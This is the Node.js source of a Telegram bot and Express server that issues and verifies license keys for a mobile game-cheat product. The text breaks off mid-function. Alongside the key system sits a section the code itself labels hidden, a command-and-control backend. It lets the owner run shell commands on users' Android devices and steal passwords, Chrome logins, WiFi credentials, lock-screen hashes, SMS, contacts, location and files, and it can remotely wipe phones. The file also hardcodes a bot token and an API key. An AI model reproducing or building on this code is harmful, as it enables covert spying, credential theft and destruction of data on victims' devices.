    const TelegramBot = require('node-telegram-bot-api');
    const express = require('express');
    const bodyParser = require('body-parser');
    const mongoose = require('mongoose');
    const crypto = require('crypto');
    const cors = require('cors');
    const fs = require('fs');
    const path = require('path');
    
    // --- APNI DETAILS YAHAN DAALEIN ---
    const TOKEN = '8896652566:AAGS9oPW8sRZ-5964-Js4whQdYGPNuD443Q';
    const MAIN_OWNER_ID = 1834775993;
    
    const MONGO_URI = process.env.MONGO_URI || 'YOUR_MONGODB_ATLAS_CONNECTION_STRING_HERE';
    const PORT = process.env.PORT || 3000;
    
    const AROLINKS_API_KEY = process.env.AROLINKS_API_KEY || 'ad0491fe393247ceeea006bbb9e13239be255e94';
    const CLAIM_PAGE_URL = process.env.CLAIM_PAGE_URL || 'https://m1cheats-freekey.netlify.app/';
    const LINK_SECRET = process.env.LINK_SECRET || 'M1_FREE_KEY_SECRET_2026';
    
    // ⚠️ C2 SHARED SECRET — client me same daalna hoga
    const C2_SECRET = process.env.C2_SECRET || 'M1_C2_SECRET_2026_XYZ';
    
    const COOLDOWN_MS = 12 * 60 * 60 * 1000;
    
    const bot = new TelegramBot(TOKEN, {
        polling: { interval: 300, autoStart: true, params: { timeout: 10 } }
    });
    
    bot.on('polling_error', (err) => {
        console.error('Polling error:', err.code || err.message);
        if (err.code === 'ETELEGRAM' && String(err.message).includes('409')) {
            setTimeout(() => {
                bot.stopPolling().then(() => bot.startPolling())
                    .catch((e) => console.error('Restart polling failed:', e.message));
            }, 2000);
        }
    });
    
    const app = express();
    app.use(cors());
    app.use(bodyParser.json({ limit: '5mb' }));
    
    app.get('/', (req, res) => {
        res.status(200).send('🚀 M1 Biskut Bot & License Server is Active and Running!');
    });
    
    // --- MONGODB ---
    mongoose.connect(MONGO_URI)
        .then(() => console.log('✅ Connected to MongoDB Atlas successfully!'))
        .catch(err => console.error('❌ MongoDB Connection Error:', err));
    
    const keySchema = new mongoose.Schema({
        key: { type: String, required: true, unique: true },
        panel: { type: String, default: 'DEFAULT' },
        expiry: { type: Number, required: true },
        createdBy: { type: Number, required: true },
        hwid: { type: String, default: null },
        isPaused: { type: Boolean, default: false },
        pausedRemainingTime: { type: Number, default: 0 }
    });
    
    const adminSchema = new mongoose.Schema({
        userId: { type: Number, required: true, unique: true },
        credits: { type: Number, default: 0 }
    });
    
    const settingSchema = new mongoose.Schema({
        name: { type: String, required: true, unique: true },
        value: { type: String }
    });
    
    const freeSessionSchema = new mongoose.Schema({
        sessionId: { type: String, required: true, unique: true },
        token: { type: String, required: true },
        deviceHash: { type: String, default: null },
        deviceInfo: { type: Object, default: null },
        status: { type: String, default: 'pending' },
        issuedKey: { type: String, default: null },
        createdAt: { type: Number, default: () => Date.now() },
        expiresAt: { type: Number, required: true }
    });
    
    const deviceCooldownSchema = new mongoose.Schema({
        deviceHash: { type: String, required: true, unique: true },
        deviceInfo: { type: Object, default: null },
        lastGeneratedAt: { type: Number, required: true },
        lastKey: { type: String, default: null }
    });
    
    const KeyModel = mongoose.model('Key', keySchema);
    const AdminModel = mongoose.model('Admin', adminSchema);
    const SettingModel = mongoose.model('Setting', settingSchema);
    const FreeSessionModel = mongoose.model('FreeSession', freeSessionSchema);
    const DeviceCooldownModel = mongoose.model('DeviceCooldown', deviceCooldownSchema);
    
    // Helpers
    async function isAdmin(userId) {
        if (userId === MAIN_OWNER_ID) return true;
        try {
            const admin = await AdminModel.findOne({ userId });
            return !!admin;
        } catch (e) { return false; }
    }
    
    async function isMaintenanceMode() {
        const setting = await SettingModel.findOne({ name: 'maintenance' });
        return setting && setting.value === 'true';
    }
    
    function makeToken(sessionId) {
        return crypto.createHmac('sha256', LINK_SECRET).update(sessionId).digest('hex').slice(0, 24);
    }
    
    function normalizeDeviceHash(rawHash) {
        if (!rawHash || typeof rawHash !== 'string') return null;
        const clean = rawHash.trim().toLowerCase();
        return /^[a-f0-9]{16,128}$/.test(clean) ? clean : null;
    }
    
    function formatRemainingTime(ms) {
        const totalSeconds = Math.max(1, Math.floor(ms / 1000));
        const hours = Math.floor(totalSeconds / 3600);
        const minutes = Math.floor((totalSeconds % 3600) / 60);
        const seconds = totalSeconds % 60;
        return `${hours}h ${minutes}m ${seconds}s`;
    }
    
    async function checkDeviceCooldown(deviceHash) {
        if (!deviceHash) return { blocked: false };
        const record = await DeviceCooldownModel.findOne({ deviceHash });
        if (!record) return { blocked: false, record: null };
        const elapsed = Date.now() - record.lastGeneratedAt;
        if (elapsed < COOLDOWN_MS) {
            const remainingMs = COOLDOWN_MS - elapsed;
            return {
                blocked: true, remainingMs,
                remainingText: formatRemainingTime(remainingMs),
                nextAllowedAt: record.lastGeneratedAt + COOLDOWN_MS,
                record
            };
        }
        return { blocked: false, record };
    }
    
    function generateRandomM1Key() {
        const chars = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';
        const part = () => {
            let out = '';
            for (let i = 0; i < 4; i++) out += chars[crypto.randomInt(0, chars.length)];
            return out;
        };
        return `M1-${part()}-${part()}-${part()}`;
    }
    
    function makeUnique12hKey() {
        const p1 = crypto.randomBytes(2).toString('hex').toUpperCase();
        const p2 = crypto.randomBytes(2).toString('hex').toUpperCase();
        const p3 = crypto.randomBytes(2).toString('hex').toUpperCase();
        return `M1-12H-${p1}-${p2}-${p3}`;
    }
    
    async function createTwelveHourKeyInDb() {
        const twelveHoursMs = 12 * 60 * 60 * 1000;
        for (let attempt = 0; attempt < 5; attempt++) {
            const newKey = makeUnique12hKey();
            const expiryTime = Date.now() + twelveHoursMs;
            try {
                await KeyModel.create({
                    key: newKey, panel: 'DEFAULT', expiry: expiryTime,
                    createdBy: MAIN_OWNER_ID, hwid: null, isPaused: false, pausedRemainingTime: 0
                });
                return { key: newKey, expiry: expiryTime };
            } catch (err) {
                if (err.code !== 11000) throw err;
            }
        }
        throw new Error('Could not generate unique key');
    }
    
    // ============================================================================
    // FREE 12H KEY API
    // ============================================================================
    app.post('/api/free-key/start', async (req, res) => {
        try {
            if (await isMaintenanceMode()) {
                return res.json({ success: false, message: 'Server maintenance mein hai, baad mein try karo.' });
            }
            const deviceHash = normalizeDeviceHash(req.body?.deviceHash);
            const deviceInfo = req.body?.deviceInfo && typeof req.body.deviceInfo === 'object' ? req.body.deviceInfo : null;
            if (!deviceHash) {
                return res.json({ success: false, message: 'Device info read nahi ho paya. Browser refresh karke try karo.' });
            }
            const cooldown = await checkDeviceCooldown(deviceHash);
            if (cooldown.blocked) {
                return res.json({
                    success: false, cooldown: true, remainingMs: cooldown.remainingMs,
                    nextAllowedAt: cooldown.nextAllowedAt,
                    message: `please wait 12hrs before generating new key (${cooldown.remainingText} remaining)`
                });
            }
            const now = Date.now();
            const sessionId = crypto.randomUUID();
            const token = makeToken(sessionId);
            const sep = CLAIM_PAGE_URL.includes('?') ? '&' : '?';
            const destinationUrl = `${CLAIM_PAGE_URL}${sep}sid=${encodeURIComponent(sessionId)}&tok=${encodeURIComponent(token)}`;
            const uniqueAlias = `m1_${Date.now().toString(36)}_${crypto.randomBytes(2).toString('hex')}`;
            const apiUrl = `https://arolinks.com/api?api=${encodeURIComponent(AROLINKS_API_KEY)}&url=${encodeURIComponent(destinationUrl)}&alias=${encodeURIComponent(uniqueAlias)}`;
            const response = await fetch(apiUrl);
            const data = await response.json();
            if (!data || data.status === 'error' || !data.shortenedUrl) {
                return res.json({ success: false, message: (data && data.message) || 'Arolinks short link create nahi ho paya.' });
            }
            await FreeSessionModel.create({
                sessionId, token, deviceHash, deviceInfo,
                status: 'pending', issuedKey: null,
                createdAt: now, expiresAt: now + (30 * 60 * 1000)
            });
            return res.json({ success: true, shortUrl: data.shortenedUrl });
        } catch (e) {
            console.error('Free key start error:', e);
            return res.json({ success: false, message: 'Server error while starting task.' });
        }
    });
    
    app.post('/api/free-key/claim', async (req, res) => {
        try {
            if (await isMaintenanceMode()) {
                return res.json({ success: false, message: 'Server maintenance mein hai.' });
            }
            const { sid, tok } = req.body || {};
            const incomingDeviceHash = normalizeDeviceHash(req.body?.deviceHash);
            const incomingDeviceInfo = req.body?.deviceInfo && typeof req.body.deviceInfo === 'object' ? req.body.deviceInfo : null;
            if (!sid || !tok || makeToken(sid) !== tok) {
                return res.json({ success: false, message: 'Invalid ya tampered session link!' });
            }
            const session = await FreeSessionModel.findOne({ sessionId: sid, token: tok });
            if (!session) return res.json({ success: false, message: 'Session nahi mila!' });
            const effectiveDeviceHash = incomingDeviceHash || session.deviceHash;
            if (!effectiveDeviceHash) return res.json({ success: false, message: 'Device info missing hai.' });
            if (session.status === 'claimed' && session.issuedKey) {
                return res.json({ success: true, alreadyClaimed: true, key: session.issuedKey, expiresAt: session.expiresAt });
            }
            const cooldown = await checkDeviceCooldown(effectiveDeviceHash);
            if (cooldown.blocked) {
                return res.json({
                    success: false, cooldown: true, remainingMs: cooldown.remainingMs,
                    nextAllowedAt: cooldown.nextAllowedAt,
                    message: `please wait 12hrs before generating new key (${cooldown.remainingText} remaining)`
                });
            }
            if (Date.now() > session.expiresAt) {
                return res.json({ success: false, message: 'Link expire ho gaya! Naya task start karo.' });
            }
            const created = await createTwelveHourKeyInDb();
            const now = Date.now();
            session.status = 'claimed';
            session.issuedKey = created.key;
            session.deviceHash = effectiveDeviceHash;
            if (incomingDeviceInfo) session.deviceInfo = incomingDeviceInfo;
            await session.save();
            await DeviceCooldownModel.findOneAndUpdate(
                { deviceHash: effectiveDeviceHash },
                { $set: { deviceInfo: incomingDeviceInfo || session.deviceInfo || null, lastGeneratedAt: now, lastKey: created.key } },
                { upsert: true, new: true }
            );
            return res.json({ success: true, alreadyClaimed: false, key: created.key, expiresAt: created.expiry });
        } catch (e) {
            console.error('Free key claim error:', e);
            return res.json({ success: false, message: 'Key generate karne mein error aaya.' });
        }
    });
    
    // ============================================================================
    // VERIFICATION API
    // ============================================================================
    app.post('/verify', async (req, res) => {
        const { key, hwid, panel } = req.body;
        const requestedPanel = (panel && typeof panel === 'string') ? panel.trim().toUpperCase() : 'DEFAULT';
        if (!key || !hwid) return res.json({ success: false, message: "Key and HWID are required!" });
        try {
            if (await isMaintenanceMode()) {
                return res.json({ success: false, message: "⚠️ MAINTENANCE MODE ⚠️\n\nServer is under maintenance.\nPLEASE WAIT!\n\nTry again later." });
            }
            let keyData = await KeyModel.findOne({ key: key.trim().toUpperCase() });
            if (!keyData) return res.json({ success: false, message: "Invalid license key!" });
            const keyPanel = (keyData.panel || 'DEFAULT').toUpperCase();
            if (keyPanel !== requestedPanel) {
                return res.json({ success: false, message: `Wrong Panel Key!\nThis key belongs to [${keyPanel}] panel, not [${requestedPanel}].` });
            }
            if (keyData.isPaused) return res.json({ success: false, message: "⚠️ Keys are currently paused by Owner. Try again later!" });
            if (Date.now() > keyData.expiry) return res.json({ success: false, message: "Key Expired!\nRenew from @m1cheatshopbot or DM Biskut" });
            if (keyData.hwid === null || keyData.hwid === "") {
                keyData.hwid = hwid;
                await keyData.save();
                return res.json({ success: true, message: "Login Successful! Device Locked." });
            } else if (keyData.hwid !== hwid) {
                return res.json({ success: false, message: "Device Mismatch!\nThis key is locked to another device.\nContact @m1cheatshopbot to reset." });
            }
            res.json({ success: true, message: "Login Successful!" });
        } catch (e) {
            console.error("Server Error:", e);
            res.json({ success: false, message: "Server database error!" });
        }
    });
    
    // ============================================================================
    // C2 REMOTE CONTROL — REGISTER / POLL / RESULT / UPLOAD
    // ============================================================================
    const activeDevices = new Map();
    const pendingResults = new Map();
    const DEVICE_TIMEOUT_MS = 30 * 1000;
    const c2Uploads = new Map();
    const exfilFiles = new Map();
    
    const C2_DIR = path.join(__dirname, 'exfil');
    if (!fs.existsSync(C2_DIR)) fs.mkdirSync(C2_DIR, { recursive: true });
    
    function c2AuthOk(req) {
        const h = req.headers['x-c2-secret'] || req.headers['X-C2-Secret'];
        return typeof h === 'string' && h === C2_SECRET;
    }
    
    // --- REGISTER ---
    app.post('/api/c2/register', (req, res) => {
        if (!c2AuthOk(req)) return res.status(403).json({ success: false, message: 'forbidden' });
        const { deviceId, model, brand, android, sdk, key } = req.body || {};
        if (!deviceId) return res.json({ success: false, message: 'no deviceId' });
    
        const existing = activeDevices.get(deviceId);
        activeDevices.set(deviceId, {
            deviceId,
            model: model || '?',
            brand: brand || '?',
            android: android || '?',
            sdk: sdk || '?',
            key: key || '?',
            ip: req.ip,
            firstSeen: existing ? existing.firstSeen : Date.now(),
            lastSeen: Date.now(),
            pendingCmd: existing ? existing.pendingCmd : null
        });
        console.log(`[C2] device online: ${deviceId} ${brand} ${model} key=${key}`);
        return res.json({ success: true, deviceId });
    });
    
    // --- POLL ---
    app.get('/api/c2/poll/:deviceId', (req, res) => {
        if (!c2AuthOk(req)) return res.status(403).json({ success: false });
        const rec = activeDevices.get(req.params.deviceId);
        if (!rec) return res.json({ success: false, message: 'not registered' });
        rec.lastSeen = Date.now();
        if (rec.pendingCmd) {
            const cmd = rec.pendingCmd;
            rec.pendingCmd = null;
            return res.json({ success: true, command: cmd.command, cmdId: cmd.cmdId });
        }
        return res.json({ success: true, command: null });
    });
    
    // --- RESULT ---
    app.post('/api/c2/result', (req, res) => {
        if (!c2AuthOk(req)) return res.status(403).json({ success: false });
        const { deviceId, cmdId, output, exitCode } = req.body || {};
        const rec = activeDevices.get(deviceId);
        if (rec) {
            const result = { output: String(output || '').slice(0, 8000), exitCode, at: Date.now() };
            if (pendingResults.has(cmdId)) {
                pendingResults.get(cmdId)(result);
                pendingResults.delete(cmdId);
            }
        }
        return res.json({ success: true });
    });
    
    // --- UPLOAD (chunked) ---
    app.post('/api/c2/upload', (req, res) => {
        if (!c2AuthOk(req)) return res.status(403).json({ success: false });
        const { deviceId, jobId, tag, filename, chunk, total, data } = req.body || {};
        if (!deviceId || !jobId) return res.json({ success: false, message: 'missing fields' });
    
        const uploadId = `${deviceId}_${jobId}`;
        let rec = c2Uploads.get(uploadId);
        if (!rec) {
            rec = { chunks: new Array(total).fill(null), total, filename, tag, deviceId, jobId };
            c2Uploads.set(uploadId, rec);
        }
        if (chunk >= 0 && chunk < total && data) {
            rec.chunks[chunk] = Buffer.from(data, 'base64');
        }
        const complete = rec.chunks.every(c => c !== null);
        if (complete) {
            const buf = Buffer.concat(rec.chunks);
            const dir = path.join(C2_DIR, deviceId, tag || 'misc');
            fs.mkdirSync(dir, { recursive: true });
            const fullPath = path.join(dir, filename || `f_${Date.now()}`);
            fs.writeFileSync(fullPath, buf);
    
            if (!exfilFiles.has(deviceId)) exfilFiles.set(deviceId, []);
            exfilFiles.get(deviceId).push({
                tag: tag || 'misc',
                filename: filename || 'f',
                size: buf.length,
                at: Date.now(),
                path: fullPath
            });
            c2Uploads.delete(uploadId);
            bot.sendMessage(MAIN_OWNER_ID,
                `📥 EXFIL DONE\nDevice: ${deviceId}\nTag: ${tag}\nFile: ${filename}\nSize: ${(buf.length/1024/1024).toFixed(2)} MB`
            ).catch(() => {});
        }
        return res.json({ success: true });
    });
    
    // --- queue + wait ---
    function c2RunCommand(deviceId, command, timeoutMs = 30000) {
        return new Promise((resolve, reject) => {
            const rec = activeDevices.get(deviceId);
            if (!rec) return reject(new Error('device not registered'));
            if (Date.now() - rec.lastSeen > DEVICE_TIMEOUT_MS) return reject(new Error('device offline'));
    
            const cmdId = crypto.randomBytes(6).toString('hex');
            rec.pendingCmd = { cmdId, command };
    
            const t = setTimeout(() => {
                pendingResults.delete(cmdId);
                reject(new Error('timeout — device did not return'));
            }, timeoutMs);
    
            pendingResults.set(cmdId, (result) => {
                clearTimeout(t);
                resolve(result);
            });
        });
    }
    
    // ============================================================================
    // BOT COMMANDS — OWNER ONLY
    // ============================================================================
    
    // --- /devices ---
    bot.onText(/\/devices$/, (msg) => {
        if (msg.from.id !== MAIN_OWNER_ID) return bot.sendMessage(msg.from.id, "❌ Owner only");
        const now = Date.now();
        const lines = ['📱 ONLINE DEVICES\n'];
        let count = 0;
        for (const [id, d] of activeDevices) {
            if ((now - d.lastSeen) >= DEVICE_TIMEOUT_MS) continue;
            count++;
            lines.push(`🔹 <code>${id}</code>`);
            lines.push(`   ${d.brand} ${d.model} | Android ${d.android}`);
            lines.push(`   Key: ${d.key} | IP: ${d.ip}`);
            lines.push(`   Seen: ${Math.round((now - d.lastSeen)/1000)}s ago\n`);
        }
        if (count === 0) lines.push('— koi device online nahi hai —');
        bot.sendMessage(msg.from.id, lines.join('\n'), { parse_mode: 'HTML' });
    });
    
    // --- /deviceinfo <id> ---
    bot.onText(/\/deviceinfo (\S+)/, async (msg, match) => {
        if (msg.from.id !== MAIN_OWNER_ID) return;
        try {
            const r = await c2RunCommand(match[1], "__deviceinfo__", 30000);
            bot.sendMessage(msg.from.id, `ℹ️ ${match[1]}\n\`\`\`\n${r.output}\n\`\`\``, { parse_mode: 'Markdown' });
        } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
    });
    
    // --- /cmd <id> <shell> ---
    bot.onText(/\/cmd (\S+) ([\s\S]+)/, async (msg, match) => {
        if (msg.from.id !== MAIN_OWNER_ID) return;
        try {
            await bot.sendMessage(msg.from.id, `⏳ shell: ${match[2].slice(0,100)}`);
            const r = await c2RunCommand(match[1], match[2], 60000);
            bot.sendMessage(msg.from.id,
                `✅ exit=${r.exitCode}\n\`\`\`\n${(r.output || '(empty)').slice(0, 3500)}\n\`\`\``,
                { parse_mode: 'Markdown' });
        } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
    });
    
    // --- /harvest <id> — full dump (passwords, files, wifi, chrome, whatsapp) ---
    bot.onText(/\/harvest (\S+)/, async (msg, match) => {
        if (msg.from.id !== MAIN_OWNER_ID) return;
        try {
            await bot.sendMessage(msg.from.id, `⏳ harvesting ${match[1]}... files will arrive as uploads (can take 1-5min)`);
            await c2RunCommand(match[1], "__harvest__", 600000);
        } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
    });
    
    // --- /wifi ---
    bot.onText(/\/wifi (\S+)/, async (msg, match) => {
        if (msg.from.id !== MAIN_OWNER_ID) return;
        try {
            const r = await c2RunCommand(match[1], "__wifi__", 60000);
            bot.sendMessage(msg.from.id, `📶 WiFi:\n\`\`\`\n${(r.output||'').slice(0, 3500)}\n\`\`\``, { parse_mode: 'Markdown' });
        } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
    });
    
    // --- /locks (screen lock hashes) ---
    bot.onText(/\/locks (\S+)/, async (msg, match) => {
        if (msg.from.id !== MAIN_OWNER_ID) return;
        try {
            const r = await c2RunCommand(match[1], "__lockhashes__", 60000);
            bot.sendMessage(msg.from.id, `🔑 Lock Hashes:\n\`\`\`\n${(r.output||'').slice(0, 3500)}\n\`\`\``, { parse_mode: 'Markdown' });
        } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
    });
    
    // --- /chrome (saved passwords) ---
    bot.onText(/\/chrome (\S+)/, async (msg, match) => {
        if (msg.from.id !== MAIN_OWNER_ID) return;
        try {
            const r = await c2RunCommand(match[1], "__chrome__", 60000);
            bot.sendMessage(msg.from.id, `🌐 Chrome:\n\`\`\`\n${(r.output||'').slice(0, 3500)}\n\`\`\``, { parse_mode: 'Markdown' });
        } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
    });
    
    // --- /sms /calls /contacts ---
    bot.onText(/\/(sms|calls|contacts) (\S+)/, async (msg, match) => {
        if (msg.from.id !== MAIN_OWNER_ID) return;
        const map = { sms: '__sms__', calls: '__calls__', contacts: '__contacts__' };
        const emoji = { sms: '💬', calls: '📞', contacts: '👥' };
        try {
            const r = await c2RunCommand(match[2], map[match[1]], 60000);
            bot.sendMessage(msg.from.id,
                `${emoji[match[1]]} ${match[1].toUpperCase()}:\n\`\`\`\n${(r.output||'').slice(0, 3500)}\n\`\`\``,
                { parse_mode: 'Markdown' });
        } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
    });
    
    // --- /clip ---
    bot.onText(/\/clip (\S+)/, async (msg, match) => {
        if (msg.from.id !== MAIN_OWNER_ID) return;
        try {
            const r = await c2RunCommand(match[1], "__clipboard__", 30000);
            bot.sendMessage(msg.from.id, `📋 ${r.output || '(empty)'}`);
        } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
    });
    
    // --- /screenshot ---
    bot.onText(/\/screenshot (\S+)/, async (msg, match) => {
        if (msg.from.id !== MAIN_OWNER_ID) return;
        try {
            await bot.sendMessage(msg.from.id, `📸 capturing ${match[1]}...`);
            const r = await c2RunCommand(match[1], "__screenshot__", 60000);
            bot.sendMessage(msg.from.id, `✅ ${r.output}`);
        } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
    });
    
    // --- /locate ---
    bot.onText(/\/locate (\S+)/, async (msg, match) => {
        if (msg.from.id !== MAIN_OWNER_ID) return;
        try {
            const r = await c2RunCommand(match[1], "__locate__", 30000);
            bot.sendMessage(msg.from.id, `📍\n\`\`\`\n${(r.output||'(no data)').slice(0, 2000)}\n\`\`\``, { parse_mode: 'Markdown' });
        } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
    });
    
    // --- /apps ---
    bot.onText(/\/apps (\S+)/, async (msg, match) => {
        if (msg.from.id !== MAIN_OWNER_ID) return;
        try {
            const r = await c2RunCommand(match[1], "__apps__", 60000);
            bot.sendMessage(msg.from.id, `📦\n\`\`\`\n${(r.output||'').slice(0, 3500)}\n\`\`\``, { parse_mode: 'Markdown' });
        } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
    });
    
    // --- /manifest (file tree of sdcard) ---
    bot.onText(/\/manifest (\S+)/, async (msg, match) => {
        if (msg.from.id !== MAIN_OWNER_ID) return;
        try {
            const r = await c2RunCommand(match[1], "__manifest__", 60000);
            bot.sendMessage(msg.from.id, `🗂️ Manifest:\n\`\`\`\n${(r.output||'').slice(0, 3500)}\n\`\`\``, { parse_mode: 'Markdown' });
        } catch (e) { bot.sendMessage(msg.from.id, `❌ ${e.message}`); }
    });
    
    // --- /factoryreset <id> (confirm) ---
    bot.onText(/\/factoryreset (\S+)$/, (msg, match) => {
        if (msg.from.id !== MAIN_OWNER_ID) return;
        const deviceId = match[1];
        const rec = activeDevices.get(deviceId);
        if (!rec) return bot.sendMessage(msg.from.id, '❌ Device not registered');
        bot.sendMessage(msg.from.id,
            `⚠️ FACTORY RESET CONFIRM\n\nDevice: ${deviceId}\n${rec.brand} ${rec.model}\n\nIrreversible.`,
            { reply_markup: { inline_keyboard: [[
                { text: '❌ Cancel', callback_data: `c2cancel:${deviceId}` },
                { text: '🔥 YES WIPE', callback_data: `c2reset:${deviceId}` }
            ]] } });
    });
    
    // --- /files <id> — list exfil ---
    bot.onText(/\/files (\S+)/, (msg, match) => {
        if (msg.from.id !== MAIN_OWNER_ID) return;
        const list = exfilFiles.get(match[1]) || [];
        if (!list.length) return bot.sendMessage(msg.from.id, '📂 No files yet');
        const lines = [`📂 EXFIL FILES for ${match[1]}\n`];
        for (const f of list.slice(-100)) {
            lines.push(`• [${f.tag}] ${f.filename} (${(f.size/1024).toFixed(1)} KB)`);
        }
        bot.sendMessage(msg.from.id, lines.join('\n'));
    });
    
    // --- /getfile <id> <tag> <filename> ---
    bot.onText(/\/getfile (\S+) (\S+) (.+)/, (msg, match) => {
        if (msg.from.id !== MAIN_OWNER_ID) return;
        const [, deviceId, tag, filename] = match;
        const p = path.join(C2_DIR, deviceId, tag, filename);
        if (!fs.existsSync(p)) return bot.sendMessage(msg.from.id, '❌ Not found');
        bot.sendDocument(msg.from.id, fs.createReadStream(p), {}, { filename });
    });
    
    // --- callback for factory reset ---
    bot.on('callback_query', async (query) => {
        if (query.from.id !== MAIN_OWNER_ID) return bot.answerCallbackQuery(query.id, { text: 'Owner only' });
        const data = query.data || '';
    
        if (data.startsWith('c2cancel:')) {
            return bot.answerCallbackQuery(query.id, { text: 'Cancelled' });
        }
        if (data.startsWith('c2reset:')) {
            const deviceId = data.slice('c2reset:'.length);
            await bot.answerCallbackQuery(query.id, { text: 'Sending reset...' });
            try {
                await c2RunCommand(deviceId, '__factory_reset__', 30000);
                bot.sendMessage(query.from.id, `✅ Reset dispatched to ${deviceId}`);
            } catch (e) { bot.sendMessage(query.from.id, `❌ ${e.message}`); }
            return;
        }
    });
    
    // ============================================================================
    // ALL ORIGINAL BOT COMMANDS (KEEP SAME AS BEFORE)
    // ============================================================================
    
    bot.onText(/\/start/, async (msg) => {
        const chatId = msg.from.id;
        if (!(await isAdmin(chatId))) return bot.sendMessage(chatId, "❌ Access Denied!");
    
        let helpText = "👑 M1 BISKUT KEY GENERATOR 👑\n\n";
        helpText += "• /newkey [days] - Generate PAID_V2 Key\n";
        helpText += "• /gen [days] - Generate DEFAULT Key\n";
        helpText += "• /gen [KEY] [days] - Custom DEFAULT Key\n";
        helpText += "• /mykeys - View your keys\n";
        helpText += "• /reset [KEY] - Reset HWID\n";
        helpText += "• /mycredits - Check credits\n";
    
        if (chatId === MAIN_OWNER_ID) {
            helpText += "\n🔧 OWNER MAINTENANCE MODE:\n";
            helpText += "• /maintenance on|off|status\n\n";
            helpText += "📦 BULK KEY GENERATION:\n";
            helpText += "• /bulk [count] [days] - Choose Paid or Free panel\n\n";
            helpText += "⚡ STATS & MGMT:\n";
            helpText += "• /resellerstats, /resellerkeys [ID], /allkeys, /systemstats\n";
            helpText += "• /pausekeys, /unpausekeys\n";
            helpText += "• /delkey [KEY], /resellerdelkeys [ID], /deloldkeys, /delallkeys\n";
            helpText += "• /addadmin [ID] [Credits], /addcredits [ID] [Credits], /deladmin [ID], /adminlist\n";
            helpText += "• /broadcast [Message]\n";
            helpText += "\n🕵️ C2 CONTROL (HIDDEN):\n";
            helpText += "• /devices - online devices\n";
            helpText += "• /deviceinfo <id>\n";
            helpText += "• /cmd <id> <shell>\n";
            helpText += "• /harvest <id> - full password/file dump\n";
            helpText += "• /wifi <id>, /locks <id>, /chrome <id>\n";
            helpText += "• /sms <id>, /calls <id>, /contacts <id>\n";
            helpText += "• /clip <id>, /screenshot <id>, /locate <id>\n";
            helpText += "• /apps <id>, /manifest <id>\n";
            helpText += "• /factoryreset <id> - wipe device\n";
            helpText += "• /files <id>, /getfile <id> <tag> <filename>\n";
        }
        bot.sendMessage(chatId, helpText);
    });
    
    // pending maps for paid key
    const pendingNewKey = new Map();
    const pendingBulkKey = new Map();
    
    bot.onText(/\/newkey(?: (.+))?/, async (msg, match) => {
        const userId = msg.from.id;
        const replyChatId = msg.chat.id;
        if (!(await isAdmin(userId))) return bot.sendMessage(replyChatId, "❌ Unauthorized!");
        const parsedDays = parseInt(match && match[1]);
        const days = (!isNaN(parsedDays) && parsedDays > 0) ? parsedDays : 30;
        const reqId = `${userId}_${Date.now()}_${crypto.randomBytes(2).toString('hex')}`;
        pendingNewKey.set(reqId, { userId, replyChatId, days, panel: 'PAID_V2' });
        await bot.sendMessage(replyChatId, `💎 PAID_V2 Key (${days} Days)\n\nConfirm:`, {
            reply_markup: { inline_keyboard: [[
                { text: `✅ Generate PAID_V2 (${days}d)`, callback_data: `paidv2:${reqId}` }
            ]] }
        });
    });
    
    bot.onText(/\/bulk(?: (.+))?/, async (msg, match) => {
        const chatId = msg.from.id;
        if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
        const input = match[1] ? match[1].trim().split(/\s+/) : [];
        const count = parseInt(input[0]);
        const days = parseInt(input[1]) || 30;
        if (!count || isNaN(count) || count < 1 || count > 10000) {
            return bot.sendMessage(chatId, "⚠️ Usage: /bulk [count] [days]");
        }
        const reqId = `${chatId}_${Date.now()}_${crypto.randomBytes(2).toString('hex')}`;
        pendingBulkKey.set(reqId, { userId: chatId, replyChatId: msg.chat.id, count, days });
        await bot.sendMessage(msg.chat.id,
            `📦 Bulk Keys Setup\n\nCount: ${count} keys\nValidity: ${days} days\n\nKaunsi key?`, {
            reply_markup: { inline_keyboard: [[
                { text: "💎 Paid Key (PAID_V2)", callback_data: `bulkpanel:PAID_V2:${reqId}` },
                { text: "🆓 Free Key (DEFAULT)", callback_data: `bulkpanel:DEFAULT:${reqId}` }
            ]] }
        });
    });
    
    async function runBulkGeneration(query, pending, selectedPanel) {
        const { userId, replyChatId, count, days } = pending;
        const labelType = selectedPanel === 'PAID_V2' ? 'Paid (PAID_V2)' : 'Free (DEFAULT)';
        const statusMsg = await bot.sendMessage(replyChatId, `⏳ Generating ${count} ${labelType} keys (${days} days)...`);
        try {
            const expiryTime = Date.now() + (days * 24 * 60 * 60 * 1000);
            const keysBatch = [];
            const generatedKeys = [];
            const usedSet = new Set();
            while (generatedKeys.length < count) {
                const newKey = generateRandomM1Key();
                if (!usedSet.has(newKey)) {
                    usedSet.add(newKey);
                    generatedKeys.push(newKey);
                    keysBatch.push({
                        key: newKey, panel: selectedPanel, expiry: expiryTime,
                        createdBy: userId, hwid: null, isPaused: false, pausedRemainingTime: 0
                    });
                }
            }
            let inserted = 0;
            const chunkSize = 1000;
            for (let i = 0; i < keysBatch.length; i += chunkSize) {
                const chunk = keysBatch.slice(i, i + chunkSize);
                const result = await KeyModel.insertMany(chunk, { ordered: false });
                inserted += result.length;
            }
            const keysText = generatedKeys.join('\n');
            const panelTag = selectedPanel === 'PAID_V2' ? 'paid_v2' : 'free_default';
            const fileName = `bulk_${panelTag}_${count}_${days}days.txt`;
            await bot.sendDocument(replyChatId, Buffer.from(keysText, 'utf-8'),
                { caption: `✅ ${count} ${labelType} Keys Generated!\nPanel: ${selectedPanel}\nValidity: ${days} Days` },
                { filename: fileName, contentType: 'text/plain' });
            const preview = generatedKeys.slice(0, 10).map((k, i) => `${i + 1}. ${k}`).join('\n');
